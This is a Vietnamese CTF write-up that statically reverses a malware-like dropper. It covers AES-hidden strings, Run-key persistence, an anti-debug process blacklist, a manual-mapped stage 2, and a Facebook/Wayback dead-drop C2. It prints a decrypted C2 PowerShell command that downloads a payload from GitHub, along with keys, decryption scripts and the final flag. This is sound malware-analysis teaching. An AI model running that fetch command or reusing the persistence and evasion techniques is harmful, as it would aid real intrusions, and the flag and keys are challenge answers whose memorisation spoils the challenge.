# CSCV2025 Reverse - Intercepted / Vicious Labyrinth

## 1. Tóm tắt

Challenge cung cấp hai artifact chính:

- `Vicious_Labyrinth.exe`: một Windows PE 64-bit đã được obfuscate/pack.
- `intercepted.bin`: dữ liệu bị mã hóa, ban đầu nhìn như nhiễu ngẫu nhiên.

`README.md` chỉ là hint dạng hình ảnh, gợi ý rằng ta đang phân tích một luồng truyền tin bị chặn. Hướng giải đúng không phải là chạy file thực thi, mà là bóc tách tĩnh từng tầng:

1. Reverse stage 1 để nhận ra cơ chế giải mã AES và loader.
2. Dump/decrypt string table, stage 2 và dropped payload từ file PE.
3. Phân tích stage 2 để hiểu cơ chế C2 qua Facebook/Wayback.
4. Decrypt command C2 đầu tiên để lấy dynamic key.
5. Dùng dynamic key để decrypt `intercepted.bin`, lấy phần thứ hai của flag.
6. Decrypt command C2 tiếp theo, tìm payload `z.bin` trên GitHub.
7. Decrypt `z.bin`, giải hệ phương trình tuyến tính để lấy phần cuối của flag.
8. Ghép các phần lại thành flag hoàn chỉnh.

Flag cuối cùng:

```text
CSCV{Madam_Herta_is_a_peerless_gem_1_g0t_l05t_1n51d3_4n_3ndl355_l4byr1nth_4nd_my_0nly_5alv4t10n_15_4_l1ttle_g1ft_f0r_4_g00d_r3v3rs3r!}
```

> Lưu ý an toàn: không cần chạy `Vicious_Labyrinth.exe`, không cần chạy dropped payload, không cần chạy PowerShell command C2. Toàn bộ lời giải có thể thực hiện bằng phân tích tĩnh và giải mã dữ liệu.

---

## 2. Phân tích stage 1: loader chính

Khi mở `Vicious_Labyrinth.exe` trong IDA, code bị làm rối bằng control-flow flattening và dynamic API resolving. Tuy nhiên có vài hàm nổi bật:

### 2.1. AES-256 key schedule

Hàm `sub_1400011B0` copy 32 byte key đầu vào rồi mở rộng thành round key. Cấu trúc vòng lặp, S-box và Rcon cho thấy đây là key schedule của AES-256.

### 2.2. AES decrypt block

Hàm `sub_1400018B0` thực hiện các bước ngược của AES:

- AddRoundKey.
- InvShiftRows.
- InvSubBytes.
- InvMixColumns.

Vì vậy hàm này là AES block decrypt cho từng block 16 byte.

### 2.3. Giải mã string table

Hàm `sub_140003410(id, out, size)` nhận một byte ID, tìm record tương ứng trong bảng `unk_1400080E0`, rồi decrypt bằng AES key `byte_1400080C0`.

Mỗi record có kích thước 258 byte:

```text
+0x00: ID byte
+0x01: ciphertext
+0x101: plaintext length
```

Sau khi dump và decrypt string table, ta thu được các chuỗi quan trọng:

```text
0x8c    SystemUpdater
0xab    Software\Microsoft\Windows\CurrentVersion\Run
0x17    advapi32.dll
0xb0    shell32.dll
0xe7    user32.dll
0x10    msvcrt.dll
0xca    %s\Microsoft\Windows\startapp
0xf4    %s\updater.exe
0xf6    %s\updater1.exe
0xcc    01
```

Ngoài ra còn có danh sách process dùng cho anti-VM/anti-debug:

```text
vboxservice.exe
vboxtray.exe
vmtoolsd.exe
vmwaretray.exe
vmwareuser.exe
VGAuthService.exe
qemu-ga.exe
ollydbg.exe
x64dbg.exe
x32dbg.exe
windbg.exe
procmon.exe
procexp.exe
ida.exe
ida64.exe
ghidra.exe
wireshark.exe
...
```

Điều này cho thấy stage 1 có hành vi rất giống malware/dropper: giấu string, kiểm tra môi trường phân tích, copy chính nó và tạo persistence.

---

## 3. Hành vi của stage 1

Từ `WinMain`, có thể rút ra các hành vi chính.

### 3.1. Mutex / single instance

Chương trình decrypt string `0xcc = "01"`, sau đó gọi API tương ứng với `CreateMutexA`. Nếu mutex đã tồn tại, chương trình có thể thoát để tránh chạy nhiều instance.

### 3.2. Persistence qua Registry Run key

Stage 1 decrypt các string liên quan đến registry:

```text
Software\Microsoft\Windows\CurrentVersion\Run
SystemUpdater
```

Flow chính:

1. Mở key `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`.
2. Kiểm tra value `SystemUpdater`.
3. Nếu chưa tồn tại, lấy đường dẫn hiện tại của file.
4. Lấy đường dẫn `%APPDATA%`.
5. Tạo thư mục `%APPDATA%\Microsoft\Windows\startapp`.
6. Copy chính nó thành `updater.exe` hoặc `updater1.exe`.
7. Ghi Run key để tự chạy lại.

Đây là persistence điển hình.

### 3.3. Anti-VM / anti-debug

Hàm `sub_140003510` gọi `NtQuerySystemInformation(SystemProcessInformation)` để enumerate process đang chạy. Tên process được so với danh sách blacklist đã decrypt. Nếu phát hiện các process như `x64dbg.exe`, `ida64.exe`, `ghidra.exe`, `wireshark.exe`, v.v., chương trình set biến:

```c
dword_140058D54 = 4919;
```

Biến này ảnh hưởng tới nhánh xử lý sau đó.

### 3.4. Decrypt và manual-map stage 2

Trong `WinMain`, có đoạn quan trọng:

```c
sub_1400011B0(v17, byte_140047A50);
memcpy(v5, &unk_140047A70, 0x10C00);
for (i = 0; i < 0x10C00; i += 16)
    sub_1400018B0(v5 + i, v17);
sub_140003CE0(...);
```

Ý nghĩa:

- `byte_140047A50`: AES-256 key.
- `unk_140047A70`: encrypted stage 2.
- `0x10C00`: kích thước stage 2 ciphertext.
- Sau khi decrypt, stage 1 manual-map stage 2 như một PE trong memory.

Các hàm `sub_140002F20`, `sub_140002FF0`, `sub_1400031A0`, `sub_140003340` lần lượt copy section, apply relocation, resolve import và gọi entrypoint.

### 3.5. Drop payload phụ

Trong `sub_140003980`, chương trình decrypt thêm blob lớn `byte_14000B850`, size `0x3C200`, cũng bằng key `byte_140047A50`, sau đó ghi ra file. Blob decrypt ra là một PE hợp lệ, có PDB path:

```text
D:\Reversing\kurukuru\x64\Release\kurukuru.pdb
```

Trong PE này có string quan trọng:

```text
Madam_Herta_is_a_peerless_gem
```

Đây là phần đầu tiên của flag.

---

## 4. Dump asset từ IDA

Vì file EXE bị pack và data global không có trong pseudocode, ta dump trực tiếp các vùng data từ IDA:

```text
byte_1400080C0      -> str_key.bin
unk_1400080E0       -> str_table.bin
byte_140047A50      -> stage_key.bin
unk_140047A70       -> stage2_ct.bin
byte_14000B850      -> dropped_ct.bin
```

Sau đó decrypt bằng AES-256-ECB:

```python
from Crypto.Cipher import AES

pt = AES.new(key, AES.MODE_ECB).decrypt(ciphertext)
```

Kết quả:

```text
decrypted_strings.txt
stage2_decrypted.bin
dropped_blob_decrypted.bin
```

`stage2_decrypted.bin` không có PE header chuẩn ở đầu, nhưng vẫn chứa code stage 2 thực tế.

---

## 5. Stage 2 và C2 qua Facebook/Wayback

Stage 2 chứa logic kiểu dispatcher. Các string ban đầu cho thấy stage 2 hỗ trợ nhiều command:

```text
start
capture
message
exec
killswitch
```

Từ hint, ta truy cập Facebook profile qua Wayback Machine:

```text
https://web.archive.org/web/20251004075452/https://www.facebook.com/people/Lmao/61578659439516/
```

Trong phần Intro/About của profile có chuỗi base64:

```text
AXS+gQu/SDzuUUIP0LDF1PEaFtuarQxEm7YmgTdaXJRsWVCPPMAOGtDXhO/S+eODFZ/Vr/yxcBRqfIhcRCXtb8MQu73LGhV7iExjVerKfpc=
```

Decrypt chuỗi này bằng static AES-256-ECB key của stage 2:

```text
8c36972db0d99c93a3bc129711e1d5f55e10224e1c871d21f5b733bc27f859fa
```

Plaintext:

```text
start 28b4ae0cb859f452d4bc5e78def99e4d23464e45e58a5e752cea4f4ed5eede2d
```

Command `start` cung cấp dynamic AES key:

```text
28b4ae0cb859f452d4bc5e78def99e4d23464e45e58a5e752cea4f4ed5eede2d
```

Dynamic key này được dùng cho các command tiếp theo và để decrypt `intercepted.bin`.

---

## 6. Decrypt `intercepted.bin`

`intercepted.bin` có kích thước chia hết cho 16 và entropy cao, giống ciphertext block cipher. Sau khi có dynamic key, format của file là:

```text
ciphertext = intercepted.bin[:-16]
iv         = intercepted.bin[-16:]
mode       = AES-256-CBC
key        = dynamic key từ C2 command start
```

Decrypt:

```python
from Crypto.Cipher import AES

key = bytes.fromhex("28b4ae0cb859f452d4bc5e78def99e4d23464e45e58a5e752cea4f4ed5eede2d")
raw = open("intercepted.bin", "rb").read()
iv = raw[-16:]
ct = raw[:-16]
pt = AES.new(key, AES.MODE_CBC, iv).decrypt(ct)
open("intercepted_decrypted.bmp", "wb").write(pt)
```

Plaintext là một ảnh BMP. Trong ảnh có Notepad ghi:

```text
compromised..... The second part of the flag is:
1_g0t_l05t_1n51d3_4n_3ndl355_l4byr1nth_4nd_my_0nly_5alv4t10n_15_4_
```

Đây là phần thứ hai của flag.

---

## 7. Các C2 snapshot tiếp theo

Chạy script lấy toàn bộ snapshot Wayback cho Facebook profile, ta thấy có 5 captures:

```text
20251004075452
20251017033722
20251017044224
20251017060423
20251018165215
```

Sau khi extract base64 candidates và thử decrypt bằng cả static key lẫn dynamic key, thu được thêm command:

```text
20251017060423  dynamic  exec powershell irm https://github.com/zdwqk/1/raw/main/1 -o $env:tmp\z
```

Không cần chạy command PowerShell này. Ta chỉ tải file tĩnh từ URL:

```bash
curl -L --proto '=https' --tlsv1.2 \
  -o c2_stage/z.bin \
  'https://github.com/zdwqk/1/raw/main/1'
```

Thông tin file:

```text
size: 2960 bytes
sha256: 6a007ec78aa601d5fdca78195bb4c011dcdbe9cc43d5704cdb1649f0292878e5
file: data
```

---

## 8. Phân tích `z.bin`

`z.bin` không phải PE/script. Nó là dữ liệu mã hóa. Kích thước 2960 bytes chia hết cho 16, phù hợp với AES block cipher.

Dùng dynamic key ở trên để decrypt `z.bin` bằng AES-256-ECB:

```python
from Crypto.Cipher import AES

key = bytes.fromhex("28b4ae0cb859f452d4bc5e78def99e4d23464e45e58a5e752cea4f4ed5eede2d")
ct = open("z.bin", "rb").read()
pt = AES.new(key, AES.MODE_ECB).decrypt(ct)
```

Plaintext sau decrypt gồm:

- 64 record chính.
- Mỗi record dài 46 byte.
- 16 byte trailer ở cuối.

Mỗi record encode một phương trình tuyến tính trên các byte unknown của part 3:

```text
coef0*x[idx0] + coef1*x[idx1] + coef2*x[idx2] + coef3*x[idx3] = rhs
```

Tổng cộng có 64 phương trình và 32 unknown. Giải hệ phương trình cho ra 32 byte ASCII.

Phần thứ ba thu được:

```text
l1ttle_g1ft_f0r_4_g00d_r3v3rs3r!
```

---

## 9. Ghép flag

Ta có ba phần:

### Part 1

Từ dropped PE `kurukuru`:

```text
Madam_Herta_is_a_peerless_gem
```

### Part 2

Từ ảnh decrypt của `intercepted.bin`:

```text
1_g0t_l05t_1n51d3_4n_3ndl355_l4byr1nth_4nd_my_0nly_5alv4t10n_15_4_
```

### Part 3

Từ `z.bin`:

```text
l1ttle_g1ft_f0r_4_g00d_r3v3rs3r!
```

Ghép lại:

```text
CSCV{Madam_Herta_is_a_peerless_gem_1_g0t_l05t_1n51d3_4n_3ndl355_l4byr1nth_4nd_my_0nly_5alv4t10n_15_4_l1ttle_g1ft_f0r_4_g00d_r3v3rs3r!}
```

---

## 10. Full solver

Solver offline nhận các asset đã dump từ IDA, `intercepted.bin` và `z.bin`:

```bash
python -m pip install pycryptodome pillow
python solve_intercepted_full.py --assets vicious_assets --intercepted intercepted.bin --z c2_stage/z.bin
```

Solver thực hiện:

1. Decrypt string table.
2. Decrypt stage 2.
3. Decrypt dropped blob.
4. Search part 1 trong dropped blob.
5. Decrypt C2 command `start`.
6. Decrypt `intercepted.bin` ra ảnh BMP/PNG.
7. Decrypt `z.bin`.
8. Parse 64 record phương trình.
9. Giải hệ phương trình tuyến tính.
10. In flag hoàn chỉnh.

Solver không thực hiện bất kỳ hành vi nguy hiểm nào:

```text
Không chạy Vicious_Labyrinth.exe.
Không chạy dropped_blob_decrypted.bin.
Không chạy z.bin.
Không chạy PowerShell command C2.
Không ghi registry.
Không tạo process lạ.
```

---

## 11. Hành vi bảo mật của mẫu

Mẫu này có nhiều hành vi giống malware:

```text
[+] AES-obfuscated strings
[+] Dynamic API resolving qua PEB/export hash
[+] Mutex single-instance
[+] Copy self vào %APPDATA%
[+] Persistence qua HKCU Run key
[+] Anti-VM / anti-debug process blacklist
[+] Decrypt và manual-map stage 2 PE
[+] Drop PE phụ ra disk
[+] Dùng Facebook/Wayback như C2 dead-drop
[+] C2 command exec tải thêm payload từ GitHub
```

Trong ngữ cảnh CTF, đây là intentional malware-like challenge. Khi phân tích thực tế, nên giữ nguyên quy trình an toàn:

- Chỉ phân tích tĩnh.
- Chỉ decrypt dữ liệu.
- Không execute bất kỳ PE/script/dropper nào.
- Nếu cần dynamic, chỉ chạy trong VM snapshot cô lập.

